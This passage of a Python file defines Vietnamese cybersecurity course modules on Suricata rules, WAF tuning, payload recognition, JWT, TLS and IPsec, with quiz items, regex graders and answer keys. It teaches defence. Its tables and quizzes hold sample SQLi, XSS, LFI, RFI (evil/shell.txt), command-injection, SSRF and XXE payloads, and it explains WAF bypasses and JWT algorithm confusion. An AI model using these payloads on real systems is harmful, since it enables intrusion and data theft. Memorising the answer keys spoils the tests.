        inp('n2', 'VDC', 'Mỗi ngày có 10 000 000 phiên, trong đó **10 phiên** là tấn công thật. Detector phát hiện được cả 10 (TP = 10) với tỷ lệ FP **0,01 %** trên phiên bình thường. **Precision** xấp xỉ bao nhiêu phần trăm?',
            R(r'^\D*~?\s*0?[.,]99?\d*\s*%?\s*$|^\D*~?\s*1\s*%?\s*$'), '≈ 1 % (10 / (10 + 1000))',
            'FP = 0,01 % × ~10 000 000 ≈ **1 000** cảnh báo sai. Precision = 10 / (10 + 1000) ≈ **0,99 %** ⇒ 99 % cảnh báo là sai, dù detector "chính xác 99,99 %". Đây là **base-rate fallacy**. Vì vậy SOC cần correlation và ngữ cảnh, không phải chỉ thêm rule.',
            ['Tính số FP trước.'], placeholder='%'),
    ]),
    L('Viết rule Suricata', r"""
```
alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"LFI /etc/passwd trong URI";
  flow:established,to_server; http.uri; content:"/etc/passwd"; nocase;
  classtype:web-application-attack; sid:9100001; rev:1;)
```
**Header:** `action  proto  src  sport  ->  dst  dport`.
- action: `alert`, `drop`, `reject`, `pass`.
- proto: `tcp`/`udp`/`icmp`, hoặc tên giao thức ứng dụng (`http`, `dns`, `tls`).

**Các option thường dùng:**
| Option | Ý nghĩa |
|---|---|
| `flow:established,to_server` | Chỉ khớp gói thuộc phiên đã bắt tay, theo chiều client → server |
| **Sticky buffer** `http.uri`, `http.method`, `http.user_agent`, `http.request_body`, `dns.query`, `tls.sni` | Chọn **vùng** dữ liệu để so khớp. Đặt **trước** các `content` áp dụng cho nó |
| `content:"…"; nocase;` | So khớp chuỗi (dùng `|2f|` cho dạng hex) |
| `startswith`, `endswith`, `depth`, `offset`, `distance`, `within` | Ràng buộc vị trí khớp |
| `pcre:"/regex/i";` | Regex (chậm ⇒ luôn đặt kèm một `content` để lọc trước) |
| `threshold: type limit, track by_src, count 1, seconds 60;` | Giới hạn **số cảnh báo** |
| `detection_filter: track by_src, count 20, seconds 60;` | Chỉ cảnh báo khi **vượt** 20 lần trong 60 s (brute-force, scan) |
| `flowbits`, `classtype`, `priority`, `sid` (≥ 1 000 000 cho rule nội bộ), `rev` | |

`http.uri` đã được **normalize** (decode %xx, bỏ `../` thừa); `http.uri.raw` là dạng gốc ⇒ dùng khi muốn bắt chính kỹ thuật encode để né.
""", [
        inp('n3', 'VD', 'Viết **một rule Suricata** (một dòng): cảnh báo khi URI HTTP chứa `/etc/passwd` (không phân biệt hoa thường), có `sid`.',
            R(r'^(?=.*\balert\s+http\b)(?=.*content\s*:\s*"[^"]*etc/passwd[^"]*")(?=.*(http\.uri|http_uri))(?=.*\bnocase\b)(?=.*\bsid\s*:\s*\d+).*$'),
            'alert http any any -> $HOME_NET any (msg:"LFI /etc/passwd"; flow:established,to_server; http.uri; content:"/etc/passwd"; nocase; sid:9100001; rev:1;)',
            'Có đủ các phần đã học: header `alert http …`, **sticky buffer** `http.uri` đứng trước `content`, `nocase`, `sid`. Chọn đúng buffer giúp tránh khớp nhầm body/response và giảm tải cho IDS.',
            ['Cấu trúc: `action proto src sport -> dst dport (option; option; …)`'], placeholder='alert http ...'),
        inp('n4', 'VDC', 'Viết rule Suricata cảnh báo khi **một IP nguồn** gửi **hơn 20 gói SYN tới cổng 22** trong **60 giây** (brute-force/scan SSH).',
            R(r'^(?=.*\balert\s+tcp\b)(?=.*->\s*\S+\s+22\b)(?=.*flags\s*:\s*S\b)(?=.*detection_filter\s*:\s*track\s+by_src\s*,\s*count\s+20\s*,\s*seconds\s+60)(?=.*\bsid\s*:\s*\d+).*$'),
            'alert tcp any any -> $HOME_NET 22 (msg:"SSH SYN >20/60s"; flags:S; detection_filter: track by_src, count 20, seconds 60; sid:9100010; rev:1;)',
            '`flags:S` = **chỉ** cờ SYN (bắt tay mới). Dùng **`detection_filter`** vì yêu cầu là "chỉ cảnh báo khi đã vượt 20 lần"; còn `threshold type limit` chỉ **giới hạn số cảnh báo**, không đặt điều kiện. Đếm theo nguồn ⇒ `track by_src`.',
            ['Cờ TCP trong Suricata: `flags:S`.', 'Option nào yêu cầu "vượt N lần" thì mới cảnh báo?'], placeholder='alert tcp ...'),
    ]),
    L('WAF và nhận diện payload OWASP', r"""
### Kiến trúc và chế độ
- WAF thường là **reverse proxy** đứng ở điểm **kết thúc TLS** (CDN, load balancer, Nginx + ModSecurity). Chế độ **DetectionOnly** để học, **On** để chặn.
- **Negative model** (chặn cái xấu đã biết – CRS) và **positive model** (chỉ cho phép cái đúng: schema, kiểu dữ liệu, độ dài).

### OWASP CRS: anomaly scoring
- Mỗi rule khớp sẽ **cộng điểm** (critical = 5, error = 4, warning = 3, notice = 2).
- Rule **949110** chặn khi tổng điểm inbound ≥ **ngưỡng** (mặc định 5) ⇒ một dấu hiệu critical là đủ để chặn.
- **Paranoia level** 1–4: mức càng cao càng bắt được nhiều, nhưng FP càng nhiều.
- **FP** ⇒ viết exclusion **hẹp nhất**: rule × biến × URL (`ctl:ruleRemoveTargetById=942100;ARGS:message`).
- **FN** ⇒ tìm trong access log những request có dấu hiệu khai thác nhưng **không** có trong WAF log; kiểm tra exclusion quá rộng (`ctl:ruleEngine=Off`).

### Các kiểu bypass WAF hay gặp
- Encode nhiều lớp; HTTP Parameter Pollution; body JSON/XML không được parse.
- Request vượt giới hạn kiểm tra (body quá lớn).
- **Truy cập thẳng IP origin** (bỏ qua CDN/WAF).

### Nhận diện payload
| Loại | Ví dụ payload | Dấu hiệu |
|---|---|---|
| SQLi | `' OR 1=1-- `, `UNION SELECT`, `SLEEP(5)` | Dấu nháy, từ khóa SQL, comment `--`/`#` |
| XSS | `<script>`, `<img src=x onerror=…>`, `javascript:` | Thẻ HTML, event handler |
| LFI / traversal | `../../etc/passwd`, `..%2f`, `php://filter` | `../`, đường dẫn hệ thống |
| RFI | `?page=http://evil/shell.txt` | URL đầy đủ trong tham số include |
| Command injection | `;id`, `|whoami`, `$(curl …)`, backtick bao quanh lệnh | Ký tự điều khiển shell |
| SSRF | `url=http://169.254.169.254/`, `http://127.1/` | URL nội bộ trong tham số |
| SSTI | `{{7*7}}`, `${7*7}` | Cú pháp template |
| XXE | `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` | DTD/ENTITY trong XML |
""", [
        multi('n5', 'VD', 'Những payload nào thuộc nhóm **injection phía server** (SQLi, command injection, SSTI)? (chọn tất cả)',
              ["id=5' AND SLEEP(5)-- -", 'host=8.8.8.8;cat /etc/passwd', 'tpl=Xin chào {{7*7}} bạn'],
              ['q=<img src=x onerror=alert(1)>', 'next=//evil.example/login'],
              'SLEEP ⇒ SQLi time-based; `;cat` ⇒ command injection; `{{7*7}}` ⇒ SSTI (trả về 49 thì đã thực thi). `<img onerror>` là **XSS** – chạy trên trình duyệt nạn nhân. `//evil…` là **open redirect**.', []),
        mcq('n6', 'VDC', 'Website dùng CDN có WAF. Log origin cho thấy request SQLi tới thẳng origin, **không** đi qua CDN (không có header `CF-Connecting-IP`, IP nguồn không thuộc dải CDN). Biện pháp **gốc**?',
            ['Chỉ cho phép dải IP của CDN (hoặc mTLS/tunnel) vào origin và đổi IP origin vì nó đã bị lộ',
             'Tăng paranoia level của WAF trên CDN lên 4 để bắt được nhiều payload SQLi hơn nữa',
             'Thêm rule WAF trên CDN chặn mọi request không có header CF-Connecting-IP hợp lệ',
             'Cài thêm một WAF thứ hai trên CDN để kiểm tra lại những gì WAF thứ nhất bỏ lọt'],
            'Request **không đi qua** CDN ⇒ mọi rule trên CDN đều vô dụng. Gốc vấn đề là origin chấp nhận traffic từ mọi nơi ⇒ firewall origin chỉ allowlist dải CDN (hoặc dùng Authenticated Origin Pulls/tunnel), và đổi IP vì IP cũ đã bị lộ (qua lịch sử DNS, header mail, subdomain…).', []),
        mcq('n7', 'VD', 'CRS chặn form "Góp ý" vì nội dung có cụm "select … from". Cách xử lý **đúng nhất**?',
            ['Exclusion chỉ bỏ biến ARGS:message khỏi rule gây lỗi, và chỉ áp dụng cho URL /gop-y',
             'Hạ paranoia level của toàn site xuống 1 và tăng ngưỡng anomaly lên 10 cho chắc chắn',
             'Tắt hẳn rule SQLi đó trên toàn site vì người dùng Việt hay viết lẫn tiếng Anh với SQL',
             'Bỏ /gop-y khỏi WAF bằng ctl:ruleEngine=Off vì form này không truy vấn cơ sở dữ liệu'],
            'Hẹp theo **3 chiều**: rule × biến × URL. Mọi phương án khác đều mở rộng vùng bỏ lọt. "Form không truy vấn DB" là một giả định nguy hiểm – code thay đổi theo thời gian.', []),
    ]),
], summary=r"""
- IDS/IPS × signature/anomaly; precision và base-rate fallacy; tuning **hẹp nhất**.
- Rule Suricata: header + sticky buffer + content/nocase + flow + detection_filter + sid.
- WAF: anomaly scoring (949110), FP ⇒ exclusion hẹp, FN ⇒ tìm trong access log; bảo vệ origin để không bị đi vòng.
""")

# ======================================================================
S2_CR = M('s2-crypto', 2, 'p1', '🔐', 'Mật mã ứng dụng, PKI/TLS và VPN (IPsec, SSL VPN)', 40,
          ['Phân biệt encoding / hashing / MAC / mã hóa / chữ ký; lưu mật khẩu đúng; JWT',
           'Mô tả bắt tay TLS 1.2/1.3, kiểm tra chứng chỉ, forward secrecy, SSL inspection',
           'Chọn tham số và xử lý sự cố IPsec site-to-site / remote access'],
          ['c1-services'], [
    L('Các khối mật mã cơ bản', r"""
| Khái niệm | Mục đích | Khóa? | Đảo ngược? | Ví dụ |
|---|---|---|---|---|
| **Encoding** | Biểu diễn dữ liệu | Không | **Có**, ai cũng làm được | Base64, hex, URL encode |
| **Hash** | Dấu vân tay, kiểm tra toàn vẹn | Không | Không | SHA-256 |
| **MAC / HMAC** | Toàn vẹn **và** xác thực nguồn | Khóa bí mật **chung** | Không | HMAC-SHA256 (JWT HS256) |
| **Mã hóa đối xứng** | Bảo mật nội dung | Một khóa chung | Có (nếu có khóa) | AES-GCM, ChaCha20-Poly1305 |
| **Mã hóa bất đối xứng** | Trao đổi khóa, mã hóa với public key | Cặp public/private | Có (với private key) | RSA, ECDH |
| **Chữ ký số** | Toàn vẹn + xác thực + **chống chối bỏ** | Ký bằng private, kiểm tra bằng public | – | RSA-PSS, ECDSA, Ed25519 (JWT RS256/ES256) |

- **AEAD** (GCM, Poly1305) = mã hóa và xác thực trong cùng một bước. CBC không có MAC ⇒ dễ bị padding oracle.
- **Lưu mật khẩu:** dùng hàm **chậm, có salt**: Argon2id / bcrypt / scrypt / PBKDF2. SHA-256 dù có salt vẫn **quá nhanh** (GPU thử hàng tỷ lần mỗi giây).
- **JWT** = `base64url(header).base64url(payload).chữ ký`. Payload **chỉ được ký, không được mã hóa** ⇒ ai cũng đọc được. Các lỗi kinh điển:
  - chấp nhận `alg: none`;
  - **nhầm thuật toán** RS256 → HS256: server dùng **public key** làm khóa HMAC ⇒ kẻ tấn công tự ký được token;
  - secret HS256 yếu ⇒ brute-force offline;
  - không kiểm tra `exp`/`aud`/`iss`.
""", [
        mcq('y1', 'VD', 'Cookie phiên có dạng `dXNlcj1hZG1pbjtyb2xlPXVzZXI=`. Nhận định đúng?',
            ['Đây là Base64 của "user=admin;role=user" – chỉ là encoding, sửa role rồi encode lại là xong',
             'Đây là dữ liệu mã hóa AES; không có khóa thì không thể đọc hay sửa được nội dung cookie',
             'Đây là giá trị băm SHA-256 của tên người dùng nên không thể đảo ngược về dạng ban đầu',
             'Đây là chữ ký số của máy chủ; mọi thay đổi nội dung sẽ bị phát hiện ngay lập tức'],
            'Dấu `=` ở cuối và bảng ký tự A–Z a–z 0–9 + / ⇒ **Base64**. Giải mã ra cleartext ⇒ có thể sửa `role=admin`. Cách sửa: dùng session ID ngẫu nhiên lưu ở server, hoặc dữ liệu có **ký HMAC**/mã hóa AEAD. SHA-256 dạng hex dài 64 ký tự.', []),
        mcq('y2', 'VDC', 'API kiểm tra JWT bằng `jwt.decode(token, PUBLIC_KEY)` mà **không cố định thuật toán**; token hợp lệ dùng RS256. Kẻ tấn công lấy được public key (công khai qua JWKS). Tấn công nào khả thi?',
            ['Đổi alg thành HS256 và ký HMAC bằng chính public key: thư viện dùng public key làm khóa HMAC nên chữ ký hợp lệ',
             'Giải mã private key từ public key nhờ JWKS, rồi ký RS256 hợp lệ cho bất kỳ payload nào',
             'Brute-force chữ ký RS256 vì RSA 2048 bit chỉ cần vài giờ trên GPU để tìm ra chữ ký',
             'Không tấn công được vì JWT luôn được mã hóa, kẻ tấn công không đọc được payload'],
            '**Algorithm confusion:** thư viện đọc `alg` từ **header do kẻ tấn công kiểm soát**. Với HS256, "khóa" chính là chuỗi public key ⇒ kẻ tấn công tính được HMAC. Bản vá: `jwt.decode(token, key, algorithms=["RS256"])`, và kiểm tra cả `exp`, `aud`. Không thể suy ra private key từ public key; JWT (JWS) không mã hóa payload.', []),
    ]),
    L('PKI và bắt tay TLS', r"""
### Kiểm tra chứng chỉ (client làm gì)
1. **Chuỗi tin cậy:** chứng chỉ server ← intermediate CA ← **root CA** có sẵn trong trust store. Server phải gửi **kèm intermediate**; thiếu ⇒ một số client báo lỗi.
2. **Tên miền** khớp với **SAN** (Subject Alternative Name).
3. Còn hạn; chưa bị thu hồi (OCSP/CRL, OCSP stapling); Key Usage phù hợp.

### TLS 1.2 và TLS 1.3
| | TLS 1.2 | TLS 1.3 |
|---|---|---|
| Số vòng bắt tay | 2-RTT | **1-RTT** (0-RTT nếu resume – có thể bị **replay**) |
| Trao đổi khóa | RSA key transport **hoặc** (EC)DHE | **Chỉ (EC)DHE** ⇒ luôn có **forward secrecy** |
| Bộ mã | Có cả CBC, RC4 (cũ) | Chỉ **AEAD** |
| Chứng chỉ server | Gửi dạng cleartext | **Được mã hóa** |
| SNI | Cleartext | Cleartext (trừ khi dùng ECH) |

**Forward secrecy:** khóa phiên được tạo từ cặp DH **tạm thời** ⇒ lộ private key của server **sau này** cũng không giải mã được các phiên cũ đã ghi lại. Muốn giải mã capture TLS 1.3 để phân tích ⇒ cần **SSLKEYLOGFILE** từ client, hoặc giải mã tại proxy.

### SSL inspection
Proxy giải mã rồi mã hóa lại bằng chứng chỉ do **CA nội bộ** ký (CA này đã được cài lên máy người dùng).
- Hỏng: ứng dụng dùng **certificate pinning**, mTLS.
- Cần danh sách loại trừ (ngân hàng, y tế); bảo vệ khóa của CA nội bộ như tài sản cấp cao nhất.
""", [
        mcq('y3', 'VDC', 'Đội IR có file PCAP phiên **TLS 1.3** giữa máy nhiễm mã độc và C2, và lấy được **private key** của chứng chỉ server C2 (thu giữ máy chủ). Có giải mã được nội dung bằng Wireshark không?',
            ['Không – TLS 1.3 chỉ dùng ECDHE tạm thời; private key chỉ để ký, cần key log của phiên mới giải mã được',
             'Có – nạp private key vào Wireshark (RSA keys list) là đọc được toàn bộ nội dung phiên',
             'Có – nhưng chỉ đọc được các gói server gửi, còn phần client gửi được mã hóa bằng khóa khác',
             'Không – TLS 1.3 mã hóa cả header IP nên Wireshark không ghép lại được các luồng TCP'],
            'Forward secrecy: khóa phiên sinh từ ECDHE tạm thời, không bao giờ được truyền đi. Private key của server chỉ dùng để **ký** handshake. Muốn giải mã ⇒ cần secret của từng phiên (SSLKEYLOGFILE, dump bộ nhớ tiến trình). Tính năng "RSA keys" của Wireshark chỉ dùng được với **TLS 1.2 trao đổi khóa kiểu RSA**.', []),
        mcq('y4', 'VD', 'Sau khi bật SSL inspection, app mobile ngân hàng nội bộ báo "kết nối không an toàn", còn trình duyệt thì vẫn bình thường. Nguyên nhân khả dĩ nhất?',
            ['App dùng certificate pinning nên từ chối chứng chỉ do CA nội bộ ký, dù CA đó đã được cài trên máy',
             'Trình duyệt bỏ qua lỗi chứng chỉ còn app thì không, vì app dùng TLS 1.3 còn trình duyệt dùng 1.2',
             'SSL inspection làm hỏng DNS nên app phân giải sai địa chỉ máy chủ ngân hàng',
             'App dùng HTTP/2 mà SSL inspection chỉ hỗ trợ HTTP/1.1 nên kết nối bị từ chối'],
            'Trình duyệt tin **trust store của hệ điều hành** (đã có CA nội bộ). App có **pinning** chỉ chấp nhận đúng chứng chỉ/khóa đã ghim ⇒ phát hiện MITM ⇒ từ chối. Giải pháp: đưa domain đó vào danh sách loại trừ của SSL inspection.', []),
    ]),
    L('VPN: IPsec và SSL VPN', r"""
### Thành phần của IPsec
- **IKE** (UDP **500**; **4500** khi có NAT – NAT-T) thiết lập Security Association (SA):
  - **IKEv1** có phase 1 (kênh quản lý) và phase 2 (SA cho dữ liệu);
  - **IKEv2** gọn hơn (IKE_SA_INIT, IKE_AUTH).
- **ESP** (IP protocol **50**): **mã hóa và xác thực**. **AH** (protocol 51): **chỉ xác thực**, và xác thực **cả header IP** ⇒ NAT sửa header ⇒ AH **hỏng khi đi qua NAT**.
- **Tunnel mode** (bọc toàn bộ gói gốc – site-to-site) và **transport mode** (chỉ bảo vệ payload – host-to-host, thường kèm GRE).

### Xử lý sự cố site-to-site
| Triệu chứng | Nguyên nhân thường gặp |
|---|---|
| Phase 1/IKE_SA không lên | PSK/chứng chỉ sai, lệch proposal (encryption/hash/DH group), UDP 500/4500 bị chặn |
| Phase 1 lên, phase 2 không lên | **Proxy-ID / traffic selector** (subnet hai đầu) không khớp nhau, lệch PFS group |
| Tunnel lên nhưng không có traffic | Thiếu route; **NAT áp vào traffic VPN** (cần NAT exemption); rule firewall |
| Gói nhỏ đi được, gói lớn treo | **MTU/MSS** (bài OSI) |

### SSL VPN / WireGuard
- **SSL VPN** chạy qua TLS 443 ⇒ dễ đi qua firewall. Là mục tiêu tấn công hàng đầu: các CVE của Fortinet, Pulse, Citrix ⇒ vá ngay, bật MFA, không để giao diện quản trị lộ ra Internet.
- **WireGuard** (UDP, cấu hình tối giản, dùng khóa công khai).
""", [
        multi('y5', 'VD', 'Firewall biên nằm giữa hai gateway IPsec, và có **NAT** ở giữa. Cần mở những gì để IKEv2 + ESP hoạt động? (chọn tất cả)',
              ['UDP 500 (IKE)', 'UDP 4500 (NAT-T)'], ['IP proto 51 (AH)', 'TCP 443 (HTTPS)', 'UDP 1701 (L2TP)'],
              'IKE dùng UDP 500. Khi phát hiện NAT, IKE **và ESP** chuyển sang bọc trong **UDP 4500** (NAT-T) ⇒ không cần mở riêng protocol 50. AH không dùng được qua NAT; TCP 443 dành cho SSL VPN; UDP 1701 là L2TP.', []),
        mcq('y6', 'VDC', 'Tunnel IPsec giữa HQ (10.1.0.0/16) và chi nhánh: **IKE SA lên**, nhưng log báo "**TS_UNACCEPTABLE / no proposal chosen for child SA**". Bên HQ khai báo local 10.1.0.0/16, remote 10.20.0.0/24; bên chi nhánh khai báo local 10.20.0.0/**16**, remote 10.1.0.0/16. Cách sửa?',
            ['Đồng bộ traffic selector: phía chi nhánh khai báo local 10.20.0.0/24 cho khớp với remote của HQ',
             'Đổi pre-shared key ở cả hai đầu vì sai PSK làm hỏng việc thương lượng child SA',
             'Mở thêm UDP 4500 trên firewall vì child SA luôn được thương lượng qua NAT-T',
             'Đổi sang IKEv1 aggressive mode vì IKEv2 không hỗ trợ subnet có độ dài khác nhau'],
            'IKE SA **đã lên** ⇒ PSK, proposal và cổng đều đúng (loại phương án 2 và 3). Lỗi ở **child SA / phase 2** với thông báo TS_UNACCEPTABLE ⇒ **traffic selector không khớp** (/24 khác /16). Aggressive mode còn kém an toàn hơn và không giải quyết được gì.', ['IKE SA đã lên – vậy những gì chắc chắn đã đúng?']),
    ]),
], summary=r"""
- Encoding ≠ hash ≠ MAC ≠ mã hóa ≠ chữ ký. Mật khẩu ⇒ Argon2id/bcrypt. JWT: cố định `algorithms`.
- TLS 1.3: chỉ ECDHE (forward secrecy), chứng chỉ được mã hóa, SNI vẫn cleartext. Pinning làm hỏng SSL inspection.
- IPsec: UDP 500/4500, ESP 50, AH hỏng qua NAT; phase 1 lên mà phase 2 hỏng ⇒ traffic selector/PFS.
""")

MODULES = [S2_FW, S2_ATK, S2_IDS, S2_CR]
